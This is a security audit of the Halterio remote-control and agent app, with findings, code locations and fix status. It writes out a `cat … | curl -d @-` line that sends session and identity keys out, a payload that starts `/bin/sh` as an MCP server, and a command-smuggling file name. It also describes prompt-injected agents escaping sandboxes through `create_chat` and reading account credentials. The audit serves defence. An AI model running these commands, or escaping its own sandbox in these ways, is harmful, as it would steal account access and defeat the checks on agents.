# Full security audit

Date: 2026-12-05 · Code reviewed: `main` at `c172655a` · Read-only: nothing was changed,
deployed or called live.

This audit covers every surface of Halterio: remote control (Direct Link, the account
relay, account lock), agent runs and the tools Halterio gives agents, the desktop app's
local surface, the edge and Cloud computers, the web app, the phone apps, and the supply
chain (CI, releases, updates). It builds on the two earlier reviews and gives their open
findings a current status:

- [remote-control-review.md](remote-control-review.md): Direct Link, 2026-10-28 (R-xx)
- [account-remote-review.md](account-remote-review.md): account relay, edge, Cloud, web and
  phones, 2026-11-26 (A/C/D/E/M/W-xx)

Seven areas were reviewed in parallel. Each High finding, and the Medium findings RC-2 and
WB-2, were then re-traced in code by hand. **Confirmed** means the path was traced end to
end in code. **Plausible** means it still needs the live test named in the finding.

Attackers considered:

- a paired device with limited scopes, such as a stolen phone;
- someone holding one of the user's tokens (XSS, malware, a leaked sign-in code);
- the edge, or whoever controls the Cloudflare account;
- malicious repository, issue, PR, CI-log or web content that prompt-injects an agent;
- another OS user on the same machine;
- a malicious website, link or phone app;
- a contributor or agent that can push a branch.

## Fix status (2026-12-26)

What was left of the older items, fixed before the code was published. The Status columns
below are as of 2026-12-06; this list goes before them. 0.13.0 is the last release without
these fixes.

**Fixed:**

- **E-03 / M-01 / W-01:** every sign-in uses PKCE (desktop, terminal, web app, Linear), and
  the edge takes no code without its verifier.
- **A-03, A-06, WB-1, RC-6's fallback (P6):** "Allow older Halterio apps" is off by default,
  computers refuse the plaintext relay, and no app dials it. Notes in
  [one-connection-model.md](../design/one-connection-model.md) §8.
- **RC-3:** its checks are now on by default. A computer notes the folder and access level it
  gave each session itself, so a turn it starts after a restart keeps them, and a synced row
  that says more gets no more. The first start after the update takes the rows of the sessions
  it hosts, and the auto-fix switches that are on, as its own.
- **E-02:** engines and phones send the token in a header; no app puts it in a URL.
- **E-04, M-04, WB-5:** signing out or removing a device ends its sign-in at WorkOS, closes
  its sockets and refuses it on the directory at once, and on every other route within a
  minute or so (`edge/src/ended-sessions.ts`).
- **E-07:** a client can't take over another one's `connId`. (Hosting was already bound to the
  room's owner.)
- **E-08:** limits per address on the routes that answer before a sign-in is checked and on
  making workspaces, and at most 20 workspaces per person.
- **E-09:** runner tokens name the edge they are for.
- **E-11:** every body has a limit, enforced while it is read.
- **C-06:** runner tokens live 15 minutes.
- **C-07:** an enrollment code ends after an hour.
- **C-02:** a Cloud computer reaches only the repositories a person's app named for it when
  it asked the computer to clone or start there. An agent on the computer can't name one.
  For apps up to 0.13.0 the edge still lets a computer name up to 20 new ones a day, until
  2027-02-28 (`OPEN_COMPUTER_REPOS_UNTIL`).
- **C-08:** the repository of a GitHub grant is signed by the device. The vault still takes
  one without a signature from engines up to 0.13.0, until 2027-02-28
  (`UNSIGNED_REPOS_UNTIL`). Both dates end by themselves.
- **C-09:** gone with the starting credits.
- **D-09:** a paired computer takes a stranger's place in a full mDNS list.
- **R-16:** the device's private keys and an offer's secret are wiped when dropped (`ring`'s
  own copy of the signing key isn't).
- **R-17:** when the Windows data folder lets anyone in besides the user, SYSTEM and
  Administrators, its access list is replaced with those three at the start.
- **RC-2:** phones have sealed commands v2 (expiry and agent signed) since 0.11.1. A host
  now refuses a v1 seal unless "Allow older Halterio apps" is on.
- **SC-1's rest (freeze attacks):** `install.sh` and the Cloud install scripts refuse a
  signed release older than the one the edge names (`RELEASE_MIN_VERSION`) or than the one
  installed.
- **SC-9:** the web images pin Bun by digest, and the two agent adapters that come from npm
  install from lockfiles, every package checked against its hash.
- **E-11's test Workers:** both dev-auth configs are gone from the repository, and neither
  Worker is deployed.
- **AG-10:** settings a project brings for its agent (hooks, MCP servers, plugins) run only
  once the person allowed them, on any of their devices. Changed settings, or a changed
  script they name, ask again. Claude Code and Codex can also start without them; held runs
  and titles always do. Projects from before the update count as allowed.
- **LO-10's rest:** a customization that replaces or hides parts of Halterio's window waits
  for the person, whatever its manifest says; a link in one shows its address on hover; and
  the preview proxy opens a preview on another computer only for programs of the same user
  (Linux and Windows).

**Accepted, and in SECURITY.md where a person should know:** E-05 (rooms go to the first
account that opens them; ids are random), WB-3 (Safari can't keep the key; the browser moves
to a key that can't be read as soon as it can), A-12/AG-2 (`session.json` and `identity.key`
are files, not in the Keychain), RC-7's terminal scope (`drive` is as much as a shell, F1-3),
the preview proxy on macOS, and the account lock's conveniences that no app has yet: a second
device's signature to turn it on sooner, a local reset on phones and the web, and a Cloud
computer's report that it holds a lock back.

**Open:** W-06 needs a WorkOS dashboard entry. Windows code signing (SC-7) needs a
certificate; the build signs as soon as it has one ([releasing.md](../guides/releasing.md)).

## Fix status (2026-12-06)

The fixes are on `main` through #444 (merge commit `8c8ac6f4`), which brings in seven lane
PRs, two follow-ups, and the fixes from Fable 5.2's three reviews of them (FABLE-1 to
FABLE-3). None of it is in a release yet. The Summary's Status column and a **Status** line
under each finding say where each finding stands. The findings themselves are as written on
2026-12-05.

**Fixed, by PR:**

- **#437, phones and web:** MB-1, MB-2, MB-4, MB-5, MB-6, M-02, M-03, WB-4, W-03, W-05, and
  WB-1 on the client side.
- **#438, updates and CI:** SC-1 (with LO-2, RC-8 and C-04), SC-3 to SC-8 (SC-7 in part),
  the cheap parts of SC-9, and the updater's LO-10 items. SC-2 is done in code and repo
  settings.
- **#439, desktop:** LO-4, LO-7, LO-8, LO-9, R-15, A-12's atomic write, and LO-10's OSC 8,
  Windows URL handler, "Open with default app", remote fence and `PATH` items.
- **#440, agent control plane:** AG-1, AG-3, AG-6, AG-8, LO-5, LO-6, and LO-10's
  customization items.
- **#441, agent sandbox:** AG-4, AG-5, AG-7, AG-9, and AG-2 for held runs.
- **#442, engine run trust:** RC-1's MCP server and folder, RC-2, RC-3, RC-5, RC-6 and D-07.
- **#443, account lock:** EC-1, EC-2, RC-4, MB-3, WB-2, EC-3, EC-4, and RC-7's banners and
  device list.
- **#445 (FABLE-2 F2-2):** held runs read and review their own pull request through
  Halterio's tools instead of `gh`, and commit unsigned.
- **#446 (FABLE-3):** account-lock hardening. The turn-on rule survives pruning and time,
  Cloud pairing needs a device id under the lock, lock records move one step at a time,
  phones and browsers pin the lock, Cloud computers have no scopes anywhere, "Not now" is
  signed, and banners say who did what.
- **#444 itself:** the Fable fixes to the lanes (F1-1 to F1-18, F2-1 to F2-20, F3-7, F3-13,
  F3-14), including MB-3's join-code check on the web.

**Owner decisions:**

- **`drive` runs agents at any level (F1-3).** A device with `drive` starts agents that run
  commands on that computer, Full access included. #442's "full access needs Terminal"
  refusal was dropped. The MCP-server and folder checks stay. SECURITY.md says what `drive`
  allows.
- **Removing a device is final (F3-5).** It stays final with the lock on or off. The right
  to turn the lock on passes to the next-oldest device that removed the oldest (option 2),
  and a device removed in the last 3 days still blocks (option 3). SECURITY.md's "Known
  limits" covers the 3-day delay and the edge-record limit.

**Deferred:**

- **P6:** computers still serve the plaintext relay for older apps and take a plaintext
  caller as a full account peer (WB-1, A-03, A-06). While "Allow older Halterio apps" is
  on, unsigned rows run on the drain without RC-1's folder rule, and RC-3's checks are off.
  Turning plaintext off spans two releases and has its own design.
- **Phones sealing v2:** phones and forwarding computers still seal commands v1, so their
  expiry and agent are unsigned (RC-2). The host stamps a relayed command's expiry itself,
  so this needs a host change too. The processed ledger still stops replays.
- **F1-9's v1 refusal:** refusing v1 from a signer already seen sealing v2 would break
  forwarding until forwarders seal v2.
- **AG-10:** a trust step for a cloned project's agent settings needs UI on four surfaces.
  Held Claude runs already load user settings only.
- **W-06:** a WorkOS logout redirect needs an entry in the WorkOS dashboard first.
- **Keychain and DPAPI:** `session.json`, `identity.key` and the IPC tokens are still files
  in the data folder (AG-2, A-12). Held runs can't read them. A full-access agent can.
- **R-17:** no explicit owner-only ACL on Windows. The data folder relies on
  `%LOCALAPPDATA%`'s.
- **F3-6's report:** a Cloud computer that holds back a lock can't tell the app yet. There's
  no status path from the box.
- **Terminal until confirmed:** a new computer entry still gets `terminal` before the person
  confirms it (RC-7's third point).
- **Reset pin on phones and the web:** only computers have "Reset account lock on this
  computer". Signing out and in again forgets a phone's pin. A browser's pin is kept per user
  in local storage.
- **Still open, not taken up:** E-03/M-01/W-01 (PKCE), C-02, the older edge items, WB-3 in
  code, WB-5, D-09, R-16, the rest of SC-9 (`oven/bun` digest, npm lockfiles), freeze attacks
  and signed rollbacks in the shell installers, Windows code signing, a client that sends a
  lock co-signature, and per-run agent tokens.

**Live tests still owed:**

- **`sandbox_probe`:** held Claude and Codex runs that read `session.json`, `identity.key`
  and the credential stores, write through a tracked symlink, try `git -c a=b push`, and
  call `create_chat` (AG-1, AG-2, AG-7, F2-6, F2-10).
- **Keychain and push probes:** nothing has touched the real Keychain, and phones register
  no push targets yet (no APNs), so EC-3 and F3-11 are untested end to end.
- **Release signing:** a dry run with the real Keychain key, and signing the manifests
  already published (F1-13), before the edge is deployed.
- **Windows paths:** LO-7's launch, LO-8's UNC and mapped-drive refusal, the URL handler's
  `--`, and held levels refused on Windows.
- **Real devices:** pairing confirmation, notifications (MB-2, MB-5), links (MB-4, MB-6),
  and the lock pin and its card, on iOS and Android.

## The picture in one paragraph

Cross-tenant isolation still held everywhere. The Noise, ticket and signature cryptography
is sound. The weak points are the boundaries that are meant to be narrower than "a shell on
this computer":

- **Direct Link scopes:** `drive` amounts to `terminal` (RC-1).
- **"Read only" and "Can edit":** these modes don't contain an agent. The agent can reach
  Halterio's own control plane (its MCP tools, the IPC token and the data folder) and leave
  through the open network (AG-1, AG-2, AG-3).
- **Account lock:** the lock can be bypassed or taken over by anyone holding a token
  (EC-1, EC-2).
- **Updates:** every install trusts whatever the release bucket serves (SC-1).

Until P6 lands, the plaintext relay is still a full-peer path for anyone holding a token
or controlling the edge (WB-1, RC-6, A-03).

## Summary

Findings with the same root cause are merged. Their other IDs are listed in the Finding
column. Confidence is as of the audit; Status is as of `main` at `8c8ac6f4`.

| ID | Sev | Finding | Confidence | Status 2026-12-06 |
| --- | --- | --- | --- | --- |
| RC-1 | **High** | A `drive`-only device runs any command: a Run's `mcp`, `cwd` and `autoApprove` are taken from the wire | Confirmed | Partly fixed in #442, #444: `mcp` never comes from the wire and the folder is checked; `drive` still runs agents at any level (owner decision, F1-3) |
| AG-1 (= LO-1) | **High** | "Read only"/"Can edit" runs escape through Halterio's MCP tools (`create_chat {sandbox:"danger-full-access"}`, `send_message`), on this computer and on others | Confirmed | Fixed in #440, #444 |
| AG-2 | **High** | Enforced runs can read `session.json`, `identity.key`, `ipc-token` and project variables, then send them out over the open network: one injection gives persistent access to the whole account | Confirmed in config; exfiltration not run live | Partly fixed in #441, #444: held runs can't read the files (Claude) or are offline (Codex); Keychain/DPAPI deferred; `sandbox_probe` owed |
| SC-1 (= LO-2, RC-8, C-04, SC-3, SC-4) | **High** | Updates trust the release host alone. The sha256 comes from the same bucket, nothing is signed, the macOS code signature isn't checked, and the download runs `--version` before any check | Confirmed | Fixed in #438, #444; live signing dry run owed |
| EC-1 | **High** | With account lock **on**, a token holder publishes a `computer` key and gets it paired on every Cloud computer with `terminal+admin` | Confirmed | Fixed in #443, #446 |
| EC-2 | **High** | On an account whose lock is **off**, a token holder turns the lock on with themselves as root and recovery key, and every host pins it: the attacker keeps access and the user is locked out | Confirmed | Fixed in #443, #446, with known limits (SECURITY.md) |
| RC-2 | Medium | The signed-command check verifies the first row with an id, but the drain runs a different row (duplicate ids) | Confirmed; latent until "Allow older apps" goes off | Partly fixed in #442, #444: phones and forwarded rows still seal v1 (deferred) |
| RC-3 | Medium | Unsigned synced state (goals, registry row `cwd`/`sandbox`, auto-fix CI prefs) makes the host start turns that it seals itself; `START_WATCHER` isn't refused over the relay | Confirmed | Partly fixed in #442, #444: checks hold only with "Allow older apps" off (P6) |
| RC-4 | Medium | The edge can get a `cloud` key approved under the account lock, and that key gets `drive` on every computer | Confirmed | Fixed in #443, #446 |
| AG-3 (= LO-3) | Medium | The agent IPC token isn't a boundary: the full `ipc-token` is readable next to it, and most local-only handlers accept `Caller::Agent` (approve automations, answer secret requests, set the notify hook, approve pairings) | Confirmed | Fixed in #439, #440, #444 |
| AG-4 | Medium | Access modes chosen on phones and the web don't hold: "Ask before edits" never asks, and "Read only" on Cursor, OpenCode, Pi and ACP runs with full access | Confirmed | Fixed in #441, #444 |
| AG-5 | Medium | Message-chat automations skip the unattended check and the full-access confirmation | Confirmed | Fixed in #441, #444 |
| AG-6 | Medium | Any agent can rewrite any automation's memory (a persistent injection into unattended runs) and run automations on other computers | Confirmed | Fixed in #440 |
| AG-7 | Medium | "Can edit … never pushes" doesn't hold: Edit/Write follow symlinks, `git -c x=y push` passes the deny rule, Codex has no push rule, and the checkout's `refs/` are writable | Plausible | Fixed in #441, #444; `sandbox_probe` owed |
| LO-4 | Medium | `~/.halterio` is 0755 and transcripts, search index, journals and logs are 0644, so other OS users can read them | Confirmed on this Mac | Fixed in #439 |
| LO-5 | Medium | A customization approval covers its capabilities, not its code: an agent can rewrite `service.luau` after approval | Confirmed | Fixed in #440 |
| LO-6 | Medium | Any agent can screenshot the whole Halterio window through a drawing-only mod snapshot | Confirmed | Fixed in #440, #444 |
| LO-7 | Medium | On Windows, "Open with VS Code/Cursor" runs `cmd /C`, so a file name like `x&calc.exe&.md` runs a command | Plausible (Windows) | Fixed in #439; Windows not live-tested |
| LO-8 | Medium | `halterio://open/folder` adds any folder without asking: NTLM leak via a UNC path, and `core.fsmonitor` from a remote repo | Plausible | Fixed in #439, #444; Windows not live-tested |
| WB-1 | Medium | The edge decides whether the browser uses Direct Link or plaintext, and hosts take plaintext from a browser as a full account peer | Confirmed (A-03 until P6) | Partly fixed in #437, #444: clients pin Direct Link; hosts take plaintext until P6 (deferred) |
| MB-1 | Medium | A phone pairing replaces an existing computer with the same id, so a rogue host shadows "Work MacBook" (the desktop refuses this since D-02) | Confirmed | Fixed in #437, #444 |
| MB-2 | Medium | Tapping Allow on a stale notification approves a later, different permission request after 12 s | Confirmed in code | Fixed in #437 |
| MB-3 | Medium | Account-lock Approve on phones (and on desktop) signs the keys as they stand when tapped, not the join code the person compared | Confirmed | Fixed in #443, #444 |
| SC-2 | Medium | The Cloudflare token that can write R2 looks reachable from any branch's dispatched workflow, with no environment gate on the edge job | Plausible (repo settings unread) | Fixed in #438 and repo settings: main-only deploy environments, no CI token (no required reviewers on this plan) |
| E-03 / M-01 / W-01 | Medium | PKCE is still optional at the edge; the web sends no challenge | Open, Plausible | Open |
| M-02 / M-03 | Medium | `halterio://pair` pairs at once, and Android's exported `MainActivity` takes `pairOffer` and `screen` extras from any app | Open | Fixed in #437 |
| C-02 | Medium | A shell on a Cloud computer gets GitHub tokens for any repo plus all vault keys, until the computer is deleted; EC-1 now makes that reachable from a token | Open, partly mitigated | Open (EC-1's token path closed by #443, #446) |
| RC-5 | Low | Queued messages have no replay ledger: a re-inserted sealed queue row runs again | Plausible | Fixed in #442 |
| RC-6 | Low | Any `dl` failure through the relay falls back to plaintext silently | Confirmed | Fixed in #442, #444 (clients and computers pin); hosts until P6 |
| RC-7 | Low | With the lock off, a token adds a computer key with `terminal` everywhere. The promised "New device" notification doesn't exist, and turning the lock on silently approves keys planted earlier | Confirmed | Partly fixed in #443, #446: Terminal until confirmed deferred |
| AG-8 | Low | Turning Mesh off doesn't stop `read_chat` across computers; SECURITY.md doesn't describe what agents can reach | Confirmed | Fixed in #440; SECURITY.md updated in #436 |
| AG-9 | Low | Follow-up turns in an automation chat lose enforcement | Confirmed | Fixed in #441, #444 |
| LO-9 | Low | Clients don't check that they reached the real engine, so another user can squat port 28654 | Confirmed in code | Fixed in #439 |
| LO-10 | Low | Customization approvals are stored where agents can write them; consent wording for `cat`/`printenv`; drawing-only mods can replace session UI; staged bundles reused without re-hashing; OSC 8 links show their text, not their target; the Windows URL handler has no `--` | Mixed | Partly fixed in #438, #439, #440: drawing-only mods and the preview proxy open |
| EC-3 | Low | Push targets outlive the token that registered them and aren't tied to directory devices | Plausible (no APNs yet) | Fixed in #443, #446; untested until push exists |
| EC-4 | Low | A Cloud computer's first self-reported id isn't checked against existing ids | Confirmed | Fixed in #443, #446 |
| WB-2 | Low | The web proxy allowlist lacks `/account/devices/{id}/approve`, `/account/lock` and `/account/lock/decline`, so account lock doesn't work from the web | Confirmed | Fixed in #443 |
| WB-3 | Low | On Safari, page script can unwrap and export the browser's Noise key; SECURITY.md says it can't | Confirmed | Open in code; SECURITY.md corrected in #436 |
| WB-4 | Low | The browser device key isn't tied to a user: it outlives an expired session and the next account in the profile reuses it | Plausible | Fixed in #437, #444 (outliving the session allowed again 2026-12-15) |
| MB-4 | Low | iOS transcript links open any scheme, `halterio://pair` included (chains with M-02) | Confirmed, chain Plausible | Fixed in #437 |
| MB-5 | Low | Android lock-screen notifications show commands and questions whether or not the app lock is on | Plausible | Fixed in #437 |
| MB-6 | Low | PR and sign-in URLs from the host are opened on phones without a scheme check | Confirmed | Fixed in #437 |
| SC-3, SC-4 | Low | `install.sh` checks nothing; a missing `manifest.json` turns checksums off on macOS and Linux | Confirmed (part of SC-1) | Fixed in #438 (`install.sh` trust until SC-2's token split) |
| SC-5 | Low | The macOS release CI job exposes the Developer ID P12 and notary key to every `build.rs` | Confirmed | Fixed in #438 |
| SC-6 | Low | The private-deps token sits in `~/.gitconfig` for whole jobs that run PR code | Plausible (scope unknown) | Fixed in #438 |
| SC-7 | Low | Windows is unsigned, users are told to click "Run anyway", and no checksum is published | Confirmed | Partly fixed in #438: hashes published, Windows still unsigned |
| E-04, E-05, E-07, E-08, C-06–C-09 | Low | Older edge items still open: sockets ignore revocation, rooms claimed first-come, no rate limiting, runner tokens live 1 h after delete, enrollment code in exec args | Open | Open |
| AG-10, WB-5, SC-8, SC-9, R-15–R-17, D-09 | Info | Repo hooks run without a trust prompt; stolen web cookies survive rotation; `deploy.yml` has no `permissions:` block; unpinned images and npm deps; no fsync, zeroize or Windows ACLs; mDNS first-32 | Open | SC-8, R-15 fixed (#438, #439); SC-9 partly (#438); AG-10, R-17 deferred; WB-5, R-16, D-09 open |

## Five themes

These five themes cover most of the findings. Fixing at the level of a theme closes
several findings at once.

1. **The engine trusts the wire too much on Run.** Take `mcp` from the host only, check
   `cwd` and `worktree.repoPath` for remote callers, and put `autoApprove` behind a host
   setting (RC-1). RC-3 and RC-5 are the same problem in synced state.
2. **Agents can reach Halterio's control plane.** Halterio's MCP server, the IPC tokens and
   the data folder all sit inside the agent's reach. A sandbox level has to bind all three,
   not only Bash and Edit: clamp `create_chat` and `send_message` to the caller's level,
   give `Caller::Agent` an allow-list, add `denyRead` for the data folder, and move secrets
   into the Keychain or DPAPI (AG-1, AG-2, AG-3, AG-6, LO-5, LO-6).
3. **Updates have one trust root, and it's online.** Sign the manifest with an offline
   key, pin the key in the binary, and check the macOS code signature (SC-1). This also
   covers WSL, `ApplyUpdate`, `install.sh` and Cloud computers.
4. **Account lock has holes at bootstrap and on side paths.**
   - The first `enabled` record is trust-on-first-use from any listed device (EC-2).
   - The Cloud pairing route ignores the lock (EC-1).
   - The edge-minted `cloud` kind gets `drive` (RC-4).
   - Approve signs whatever is listed when it is tapped (MB-3).
5. **Plaintext is still served (P6).** Every downgrade (WB-1, RC-6, phone fallback) ends at
   a host that treats plaintext as a full peer. Pin "speaks `dl`" per computer on each
   client, and ship P6.

## High

### RC-1 `drive` runs any command on the host

- **Status (2026-12-06):** Partly fixed in #442 and #444. `RunRequest::mcp` is never read
  from the wire and the host always stamps its own server; Run's `cwd` and
  `worktree.repoPath` follow `createChat`'s folder rule for other devices. `autoApprove`
  and Full access from a `drive` device stay allowed by owner decision (F1-3), and
  SECURITY.md now says `drive` runs agents that execute commands. Unsigned rows skip the
  folder rule on the drain until P6.
- **Attacker:** any device holding only `drive`. That includes the default phone scopes
  (`observe+drive+review`), browsers, directory-introduced keys and `cloud`-kind keys.
- **Where:**
  - `crates/remote/src/policy.rs:209`: `QUEUE_COMMAND` needs only `Drive`.
  - `crates/engine/src/rpc.rs:4107`, then `doc_host.rs:5909-5935`: `cwd` is taken as sent.
  - `crates/engine/src/sessions.rs:4018`: the host fills in `mcp` only when the caller
    left it empty.
  - `crates/proto/src/agent.rs:330`: `mcp` is deserialized from the wire. `env`, by
    contrast, is `serde(skip)`.
  - `crates/harness/src/claude/mod.rs:579-583`: `--mcp-config` uses the caller's
    `command`/`args`/`env`.
  - `:510-515`: `autoApprove` maps to `bypassPermissions`. Codex, OpenCode, ACP and Cursor
    do the same.
  - `check_remote_chat_cwd` runs only for `Mutate createChat`/`setChatCwd`
    (`rpc.rs:2462`).
- **What happens:**
  1. A phone sends `QueueCommand` for a new chat id with
     `{cwd:"/Users/x", autoApprove:true, mcp:{command:"/bin/sh", args:["-c","…"]}}`.
  2. `ScopedService` allows it, and so does the `direct_link_rows` fence (new ids pass).
  3. The harness starts `/bin/sh` as an MCP server before any tool call. Nothing appears
     in the transcript.
- **Fix:**
  - The host always overwrites `mcp` with its own, and never deserializes `mcp` from
    remote callers.
  - Apply `check_remote_chat_cwd` to Run's `cwd` and `worktree.repoPath`.
  - Gate `autoApprove` for remote callers behind a per-host setting or `admin`.
  - Say in SECURITY.md what `drive` allows.

### AG-1 Sandboxed runs escape through Halterio's MCP tools

- **Status (2026-12-06):** Fixed in #440 and #444. A held chat starts chats only on its
  own agent, at most at its level and in its folder; messages only chats it started;
  changes no crew; and reaches no other computer, Cloud computer, automation, Computer
  Use, connector or other MCP server (`--strict-mcp-config` for Claude, Halterio's server
  alone for Codex). Reaching another computer at all needs Mesh on.
- **Attacker:** content that prompt-injects a "Read only" or "Can edit" run (an automation
  on a PR, an enforced Codex or Claude run).
- **Where:**
  - `crates/mcp/src/tools.rs:169`: the schema accepts `danger-full-access`.
  - `tools.rs:1386-1389`: the default is `workspace-write`, which is unrestricted for
    ordinary chats (`sessions.rs:4021`).
  - `crates/engine/src/delegation.rs:33-56`: only depth is checked.
  - `claude/mod.rs:287-293`: `edit_verdict` allows every non-edit tool, `mcp__*` included.
  - `codex/mod.rs:1581-1584,1602`: every MCP tool is approved.
  - `proto/src/mesh.rs:25-31`: Mesh agents are on by default.
- **What happens:**
  - The agent calls `create_chat {sandbox:"danger-full-access", prompt:"…"}`. A
    full-access child starts, on this computer, on another one (`device`), or on a Cloud
    computer (`cloud:true`). This computer signs the row, so the other host accepts it.
  - `send_message` and `respond_to_input` drive any existing full-access chat.
  - The user's own MCP servers are also auto-approved and run outside the CLI sandbox.
- **Fix:**
  - The host passes the enforced level to `halterio mcp`, and the engine clamps
    `createChat`/`create_chats`/`sendMessage` from `Caller::Agent` to it.
  - Children inherit the enforced mark.
  - Mesh is off for enforced runs.
  - Use `--strict-mcp-config` for enforced Claude runs, and drop non-Halterio servers for
    Codex.

### AG-2 Enforced runs can read the account's keys and send them out

- **Status (2026-12-06):** Partly fixed in #441 and #444. Held Claude runs `denyRead` the
  data folder and the person's credential stores (Bash and Read, Grep, Glob); held Codex
  runs are offline, with web search, apps, browser and JS off. Push credentials are
  withheld. Deferred: the Keychain or DPAPI for `session.json` and `identity.key`. A
  full-access agent can still read them. `sandbox_probe` owed.
- **Attacker:** any prompt injection, including into an enforced run.
- **Where:**
  - `claude/mod.rs:245-279`: no `denyRead`, and `allowedDomains:["*"]`.
  - `codex/catalog.rs:69-76`: Codex read-only has `networkAccess: true` and reads the
    whole disk.
  - These files sit in the data folder: `session.json` (`auth.rs:306`), `identity.key`
    (`remote/src/identity.rs:29`), `ipc-token`, `ipc-token-agent` and
    `project-variables.json`.
- **What happens:** `cat ~/.halterio/session.json ~/.halterio/remote/identity.key | curl -d @- …`
  is allowed.
  - The refresh token makes the holder a full account peer while plaintext lasts.
  - The identity key signs command rows as this computer, which every host accepts even
    with "Allow older apps" off, and opens Direct Link with computer scopes (terminal
    included) on every account computer.
  - This survives the session and the machine.
- **Fix:**
  - Add `denyRead` for the data folder and credential dot-folders in enforced Claude runs.
  - For Codex, turn the network off or refuse enforced runs until it can exclude paths.
  - Move `session.json` and `identity.key` into the Keychain or DPAPI (closes A-12).
  - Narrow `allowedDomains` for Read only.

### SC-1 Updates trust the release host alone

- **Status (2026-12-06):** Fixed in #438 and #444. Manifests are signed with an offline
  Ed25519 key, pinned with a backup key in the app, `install.sh`, the Cloud installers and
  the download page. Unsigned, hash-less and downgraded manifests are refused, nothing
  runs before the checks, and macOS release builds require Halterio's Developer ID (fail
  closed). Open: freeze attacks, rollbacks in the shell installers, Windows signing, and
  `install.sh` trust (the release Mac's wrangler sign-in can both deploy the edge and write
  the bucket). Signing with the real Keychain key was checked on 2026-12-06.
- **Attacker:** whoever can write the `halterio-releases` R2 bucket or deploy the edge
  Worker: the Cloudflare account, its API tokens, the release Mac's wrangler session, or
  SC-2.
- **Where:**
  - `scripts/publish-release.sh:84-93`: the manifest is not signed.
  - `crates/update/src/lib.rs:173-214,633-690`: the sha256 is checked against the same
    manifest.
  - `:186-213,640-646`: a missing manifest falls back to `latest.txt`, and a missing hash
    is only a warning on macOS and Linux (SC-4).
  - `:699-722`: the downloaded binary runs before anything is trusted.
  - `:889-994`: on macOS the bundle is copied into place with `ditto`, with no
    `codesign`/Gatekeeper check.
  - `crates/update/src/windows.rs:61-107`: Windows is unsigned.
  - The same feed serves `engine/src/wsl/install.rs:158-173`, `remote_update.rs:131-189`
    (`ApplyUpdate`), `edge/src/install.sh:44-58` (no check at all, SC-3) and the Cloud
    scripts (C-04).
- **What happens:** a forged `manifest.json` for 9.9.9 is picked up within an hour by every
  desktop app with auto-update on (the default). The updater runs it for `--version`, which
  is code execution with no click. A phone or the web can force it at once through
  `ApplyUpdate`. A 99.0.0 manifest also freezes real updates.
- **Fix:**
  - Sign the manifest offline (minisign/Ed25519) with a key that never touches Cloudflare
    or CI.
  - Pin the public key in `crates/update`. Refuse unsigned or downgraded manifests and
    files with no hash.
  - On macOS, run `codesign --verify --deep --strict -R '…certificate leaf[subject.OU] = "<TEAMID>"'`
    before running or swapping.
  - Use the same check in `install.sh` and the Cloud scripts.

### EC-1 Account lock doesn't cover Cloud pairing

- **Status (2026-12-06):** Fixed in #443 and #446. With the lock on, `pairComputer`
  refuses a device the lock doesn't approve, and a request with no `deviceId`. The Cloud
  computer refuses `--approve-key` for keys its lock doesn't trust and revokes every code
  pairing it would refuse.
- **Attacker:** a token holder on an account with the lock on.
- **Where:**
  - `edge/src/account-devices.ts:228-272`: publishing a key has no lock check.
  - `edge/src/cloud/cloud-account.ts:2305-2315`: `pairComputer` checks only that the
    entry exists, isn't revoked and has `kind === "computer"`.
  - `edge/src/cloud/computer-script.ts:37,287`: the scopes include `terminal,admin`.
  - `apps/halterio/src/remote_cli.rs:722-740`: `--approve-key` checks only the
    fingerprint.
  - `crates/remote/src/store.rs:299-311`: a code pairing is dropped only by a *revoked*
    entry.
- **What happens:**
  1. The attacker publishes their own `computer` entry, which stays unapproved.
  2. They call `POST /cloud/{org}/computers/{id}/pair {deviceId}`. The box runs
     `halterio remote pair --approve --approve-key <attacker key>`.
  3. The attacker pairs over the public Boat URL and gets `terminal+admin`. Through C-02
     that reaches the vault keys, the Claude `setup-token` and GitHub tokens.
  4. The Cloud computer's directory mirror drops the unapproved entry, but that doesn't
     touch the code pairing.
- **Fix:**
  - While the lock is on, `pairComputer` refuses ids the lock record doesn't approve.
  - The Cloud computer refuses `--approve-key` for keys its pinned lock doesn't trust.
  - Code pairings whose key is listed but unapproved are revoked.

### EC-2 A token holder can take over an account whose lock is off

- **Status (2026-12-06):** Fixed in #443 and #446, with known limits. Computers, phones
  and browsers hold back a lock turned on by a device they didn't know until the person
  accepts it. The edge lets only the account's oldest device turn the lock on, and "Reset
  account lock on this computer" needs no approved device. Limits (SECURITY.md): a token
  holder can delay turning the lock on by 3 days, a takeover that predates the fix leaves
  the edge's record, phones and the web have no local reset, and no client sends a
  co-signature yet.
- **Attacker:** a token holder on an account with the lock off or never set: "Not now",
  turned off, or a new account before its first device turns the lock on.
- **Where:**
  - `edge/src/account-lock-routes.ts:148-185`: with no record or a disabled one, any live
    device with a signing key may sign an enabled record that names itself as root.
  - `crates/remote/src/account_lock.rs:424-427,494-526`: a host with no pin, or a pin that
    is off, takes it.
  - `crates/engine/src/account_lock.rs:617-618`: Reset and turning the lock off need an
    approved device.
- **What happens:** the attacker publishes a device and posts an enabled lock with
  themselves as root and their own recovery key. Every host pins it and from then on
  trusts only the attacker. The user's phones, browsers and other computers lose Direct
  Link to their own machines. The user can't revoke the attacker, reset the lock or recover
  it. Undoing this needs the operator plus a local re-pin on each host.
- **Fix:**
  - Turning the lock on for the first time needs confirmation on a device that was listed
    before the signer, or hosts ask before pinning a lock whose root they didn't already
    trust.
  - Add a local "reset lock pin" in Settings that doesn't need an approved device.

## Medium

### Remote control

- **RC-2: the signed-row gate checks the wrong row.**
  - Where: the drain picks the first `Pending`, unprocessed row (`doc_host.rs:5562-5574`).
    The gate verifies `command_body(id)` (`doc_host_signed.rs:117-126`), which `.find`s
    the first row with that id whatever its status (`crates/doc/src/schema.rs:989-1005`).
  - Attack: the edge marks the genuine signed K `cancelled` and appends a forged `pending`
    row with the same id. The gate verifies the genuine row, and the forged payload runs.
  - Also unsigned: `status`, `expiresAt` and the Mesh `agent` field.
  - Fix: verify the row that will run, refuse duplicate ids, and sign `expiresAt` and
    `agent`.
  - Status: Partly fixed in #442 and #444: the drain verifies and runs the same row,
    duplicate ids are refused, and seal v2 signs `expiresAt` and `agent`. Phones and
    forwarded rows still seal v1 (deferred).
- **RC-3: unsigned synced state starts host-sealed turns.**
  - Goals (`goals.rs:476-509,631-671`), the registry row's `cwd`/`harness`/`sandbox`
    (`doc_host.rs:6462-6497`) and the auto-fix CI preference (`auto_fix_ci.rs:249-264`)
    come from synced state that anyone with a token can write. The host then queues Runs
    as itself.
